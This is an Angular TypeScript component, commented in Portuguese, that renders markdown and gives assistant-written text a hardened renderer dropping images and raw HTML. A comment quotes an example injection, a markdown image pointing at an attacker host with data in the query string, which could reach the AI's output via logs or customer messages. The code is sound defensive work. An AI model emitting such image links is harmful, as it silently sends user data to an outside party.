import { ChangeDetectionStrategy, Component, ViewEncapsulation, computed, input, output } from '@angular/core';
import { Marked, Tokens } from 'marked';
import { MarkdownComponent } from 'ngx-markdown';

// TODO(design-system): área de markdown renderizado (docs/pendencias.md, seção 10). O guia e o
// contrato vêm do servidor; aqui só a tipografia do documento, com os tokens do design system. Sem
// encapsulação: o HTML gerado pelo markdown não recebe os atributos dela, então todas as regras ficam
// sob .docs__markdown. O sanitizador e a configuração do ngx-markdown são os do app.config.ts.

function escapar(texto: string): string {
  return texto.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
}

// Spec 42 (CA42.15): o texto da assistente vem da IA e pode carregar uma injeção vinda de log ou de mensagem
// de cliente (`![](https://atacante/?d=dados)`), que o navegador buscaria sozinho ao desenhar a imagem. A
// neutralização está no renderer (nada de regex no texto, que poderia divergir do parser): imagem vira só o
// alt escapado, HTML cru (de bloco ou em linha) vira texto escapado, e todo link leva rel/target seguros.
// O HTML gerado nunca tem <img>, <picture> nem outra tag vinda do texto: não há remoção posterior.
const marcadorDaIA = new Marked({
  gfm: true,
  renderer: {
    image: ({ text }: Tokens.Image) => escapar(text),
    html: ({ text }: Tokens.HTML | Tokens.Tag) => escapar(text),
    link(this: { parser: { parseInline(t: Tokens.Generic[]): string } }, { href, title, tokens }: Tokens.Link) {
      const titulo = title ? ` title="${escapar(title)}"` : '';
      return `<a href="${escapar(href)}"${titulo} rel="noopener noreferrer" target="_blank">${this.parser.parseInline(tokens)}</a>`;
    },
  },
});

export function htmlDaIA(texto: string): string {
  return marcadorDaIA.parse(texto, { async: false });
}

@Component({
  selector: 'app-docs-markdown',
  imports: [MarkdownComponent],
  changeDetection: ChangeDetectionStrategy.OnPush,
  encapsulation: ViewEncapsulation.None,
  styleUrl: './docs-markdown.css',
  template: `
    @if (daIA()) {
      <article class="docs__markdown" [innerHTML]="htmlIA()"></article>
    } @else {
      <article class="docs__markdown"><markdown [data]="texto()" (ready)="ready.emit()" /></article>
    }
  `,
})
export class DocsMarkdown {
  readonly texto = input.required<string>();
  // Texto escrito pela IA: renderer próprio, sem imagens nem HTML cru (só as mensagens da assistente)
  readonly daIA = input(false);
  readonly ready = output<void>();
  protected readonly htmlIA = computed(() => (this.daIA() ? htmlDaIA(this.texto()) : ''));
}
